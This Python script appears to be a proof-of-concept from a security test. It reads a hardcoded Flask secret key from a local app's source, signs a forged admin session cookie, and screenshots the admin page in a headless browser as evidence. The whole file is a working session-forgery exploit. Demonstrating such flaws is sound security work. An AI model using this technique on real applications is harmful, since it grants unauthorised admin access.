import os, re
from flask import Flask
from flask.sessions import SecureCookieSessionInterface
from playwright.sync_api import sync_playwright
from common import Server, HERE, RUN_DIR
s = Server(os.path.join(RUN_DIR, "forge")).start()
key = re.search(r"secret_key\s*=\s*'([^']+)'", open(os.path.join(s.dir, "app.py")).read()).group(1)
f = Flask("x"); f.secret_key = key
tok = SecureCookieSessionInterface().get_signing_serializer(f).dumps({"user_id": 6, "name": "Forged", "role": "admin"})
pw = sync_playwright().start(); b = pw.chromium.launch(); ctx = b.new_context(viewport={"width": 1000, "height": 560})
ctx.add_cookies([{"name": "session", "value": tok, "domain": "127.0.0.1", "path": "/"}])
p = ctx.new_page(); p.goto(s.url + "/inventory"); p.screenshot(path=os.path.join(HERE, "evidence", "forged_admin.png"))
b.close(); pw.stop(); s.stop()
